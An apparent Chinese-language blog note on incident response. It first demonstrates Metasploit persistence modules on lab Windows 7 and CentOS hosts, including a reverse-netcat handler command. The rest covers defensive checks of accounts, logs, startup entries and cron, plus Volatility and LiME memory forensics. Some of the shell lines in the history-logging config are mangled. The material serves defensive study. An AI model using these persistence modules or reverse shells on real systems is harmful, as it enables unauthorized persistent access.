---
id: 1338
title: 应急响应
date: 2025-04-16
tags: [应急响应, 应急响应, 2026]
status: published
author: K4
cover: null
---

## 一 应急响应的基本策略：

 A1 保护现场

 A2 了解拓扑架构

 B1 从攻击者角度入手

 B2 从系统痕迹入手

应急响应：核心思想是一致的

## 二 持久化访问

### 2.1 windows持久化

前置条件：

准备一台win7主机，并通过metasploit提取至system。


随后通过搜索有关于windows持久化相关的模块。

```
msf6 > search windows persistence
```


出于演示的目的，分别使用不同的模块进行持久化。

**post/windows/manage/persistence_exe**

```
use post/windows/manage/persistence_exe
set startup SYSTEM
set session 2
set rexepath /root/tools/msf/shell64.exe
```


**exploit/windows/local/s4u_persistence**

```
use exploit/windows/local/s4u_persistence
set LPORT 5001
set session 2
exploit
```


**exploit/windows/local/persistence**

```
use exploit/windows/local/persistence
set session 2
set lport 5002
set startup SYSTEM
exploit
```


**exploit/windows/local/persistence_service**

```
use exploit/windows/local/persistence_service
set session 2
set lport 5003
exploit
```


**exploit/windows/local/registry_persistence**

```

use exploit/windows/local/registry_persistence
set lport 5004
set session 2
set startup SYSTEM
exploit
```


随后在metasploit启动对应端口的监听，随后重启win7主机：


确认哪些方式在win7能够持久化访问：


```
use exploit/windows/local/s4u_persistence 能够持久化
```

### 2.2 Linux持久化

前置条件：

准备一台centos主机，并通过metasploit连接shell。


随后通过搜索有关于Linux持久化相关的模块。

```
search persistence linux
```


出于演示的目的，分别使用不同的模块进行持久化。

**exploit/linux/local/autostart_persistence**

```
set session 7
set lport 6001
exploit
```


**linux/local/service_persistence**

```
set session 1
set lport 6002
exploit
```


**exploit/linux/local/yum_package_manager_persistence**


**linux/local/rc_local_persistence**

```
set lport 6003
set session 1
exploit
```


```
如果主机重启后，metasploit需要执行如此指令：
handler -H 172.16.30.52 -P 6003 -p cmd/unix/reverse_netcat
```

## 三 应急响应

### 3.1 windows排查

```
账户相关：
query user   查看当前已登录的账号
logoff ID    命令注销已登录用户
使用mimikatz抓取可以账户密码
查看用户目录  是否存在新建用户目录  C:\Documents and Settings   C:\Users
查看对应用户的desktop与download目录下是否存在异常文件
是否存在隐藏账户  $
日志相关：
Win+R 输入 eventvwr.msc    
注意日志事件是否存在缺失现象（日志出现断点或发现存在清除痕迹）
使用日志分析工具或取证工具
杀软日志 svchost.exe  explorer.exe
系统分析：
netstat -ano    netstat -ano | findstr “port”查看端口对应的活动连接 
tasklist | findstr “PID” 查看相应PID的进程
windows任务管理器、PC Hunter、Process Explorer
系统启动相关：
开始菜单->启动项      
wmic startup list full   
msconfig

HKEY_CURRENT_USER\software\micorsoft\windows\currentversion\run
HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run
HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Runonce

计划任务:
taskschd.msc   schtasks /query /fo table /v   

HKEY_LOCAL_MACHINE \ SOFTWARE \ Microsoft \ Windows NT \ CurrentVersion \ Schedule \ TaskCache \ Tree

运行 -- 管理员运行cmd -- at 检查计算机与网络上其他计算机之间的会话或者计划任务，如有确认是否为正常连接。  ipc$
系统服务：
运行 -- services.msc 注意服务状态和启动类型，检查是否存在可疑服务。
运行 -- taskmgr 任务管理器内查看服务
敏感目录：
   %WINDIR%
   %WINDIR%\system32%TEMP%
   %LOCALAPPDATA%
   %APPDATA%
   各盘下的tmp缓存目录，例如C:\Windows\Temp
```

### 3.2 linux排查

```
 账户相关:
 /etc/passwd
 /etc/shadow
 who 查看当前登录用户
 w 查看系统信息，想知道某一时刻用户的行为
 uptime` 查看登陆多久、多少用户，负载
 awk -F: '$3==0{print $1}' /etc/passwd    **查询特权用户特权用户(uid 为 0)**
 awk '/$1|$6/{print $1}' /etc/shadow      查询可以远程登录的帐号信息
 more /etc/sudoers | grep -v "^#|^$" | grep "ALL=(ALL)"   sudo的权限
```

历史命令:

```
histroy    **/home 各帐号目录下的 `.bash_history`，查看普通帐号的历史命令**
sed -i 's/^HISTSIZE=1000/HISTSIZE=10000/g' /etc/profile   保存 1 万条命令
在 `/etc/profile` 的文件尾部添加如下行数配置信息：
USER_IP=who-uam i 2>/dev/null | awk'{print $NF}'| sed-e's/[()]//g'
if[ "$USER_IP"=""]
then
USER_IP=hostname
fi
exportHISTTIMEFORMAT="%F %T $USER_IPwhoami "
shopt-shistappend
exportPROMPT_COMMAND="history -a"

source /etc/profile   让配置生效
1 2018-07-10 19:45:39 192.168.204.1 root source /etc/profile
系统分析:
ps aux | grep pid
top 
netstat -an
lsof
计划任务及启动项：
more /etc/rc.local /etc/rc.d/rc[0~6].d 
ls -l /etc/rc.d/rc3.d/
/var/spool/cron/* /etc/crontab /etc/cron.d/* /etc/cron.daily/* /etc/cron.hourly/* /etc/cron.monthly/* /etc/cron.weekly/ /etc/anacrontab /var/spool/anacron/*
Linux 病毒查杀
chkrootkit  rkhunter   Clamav
D盾查杀webshell
文件相关： openscap 
系统完整性可以通过 rpm 自带的 -Va 来校验检查所有的 rpm 软件包，查看哪些命令是否被替换了
find 
ag
```


## 四 内存排查 Volatility

Volatility的安装：

项目地址：

```
https://github.com/volatilityfoundation/volatility3
python3 setup.py install
python3 vol.py -h
python3 vol.py -f 20230831.mem windows.pslist
python3 vol.py -f 20230831.mem windows.filescan
python3 vol.py -f 20230831.mem windows.cmdline
要制作Linux的内存镜像文件，你可以使用开源工具LiME（Linux Memory Extractor）。以下是大致的步骤：

1. 确保你的Linux系统具备以下条件：
   - 安装有kernel-devel或kernel-headers包，这些包包含必要的内核源代码。
   - 系统支持内核模块的加载和卸载。

2. 下载并编译LiME工具：
   - 在终端中执行以下命令以下载代码：`git clone https://github.com/504ensicsLabs/LiME`
   - 进入LiME目录：`cd LiME/src/`
   - 执行以下命令编译LiME：`make`

3. 加载LiME内核模块：
   - 执行以下命令以加载LiME模块并创建内存镜像文件：`insmod lime-<kernel-version>.ko "path=<输出文件路径>/lime.mem format=<输出文件格式>"`
   - 请将`<kernel-version>`替换为你正在使用的Linux内核版本号，并将`<输出文件路径>`替换为你希望保存内存镜像文件的路径，`<输出文件格式>`可以选择`lime`或`raw`。

4. 系统会进行内存提取，完成后会生成内存镜像文件。

5. 卸载LiME模块：
   - 执行以下命令以卸载LiME模块：`rmmod lime`

完成上述步骤后，你将获得一个Linux的内存镜像文件，可用于分析和研究。请注意，确保在制作内存镜像文件时系统保持稳定，并在适当的情况下备份重要数据。


yum -y install gcc make
yum -y install kernel-modules.x86_64 kernel-devel.x86_64 kernel-headers.x86_64
init 6
make
insmod lime-4.18.0-513.el8.x86_64.ko path=/root/lime.mem format=raw
insmod lime-4.18.0-513.el8.x86_64.ko path=/root/lime2.mem format=lime
rmmod lime


yum -y install golang
git clone https://github.com/volatilityfoundation/dwarf2json.git
go env -w GOPROXY=https://goproxy.cn
go build

开启CentOS-Stream-Debuginfo.repo   0-->1   
yum makecache
yum -y install kernel-debuginfo.x86_64

./dwarf2json linux --elf /usr/lib/debug/usr/lib/modules/4.18.0-513.el8.x86_64/vmlinux >>c8.json
mv c8.json centos8-4.18.0-513.el8.x86_64.json
xz -z centos8-4.18.0-513.el8.x86_64.json
wget https://downloads.volatilityfoundation.org/volatility3/symbols/linux.zip
xxxx 将新出来的zip文件添加到压缩包里
cp linux.zip /root/volatility3-2.4.1/volatility3/symbols/


python3 vol.py -f lime2.mem linux.psaux
python3 vol.py -f lime2.mem linux.bash
```


> 本文整理自个人知识库笔记，用于防御研究与技术分享。请勿对未授权系统使用。
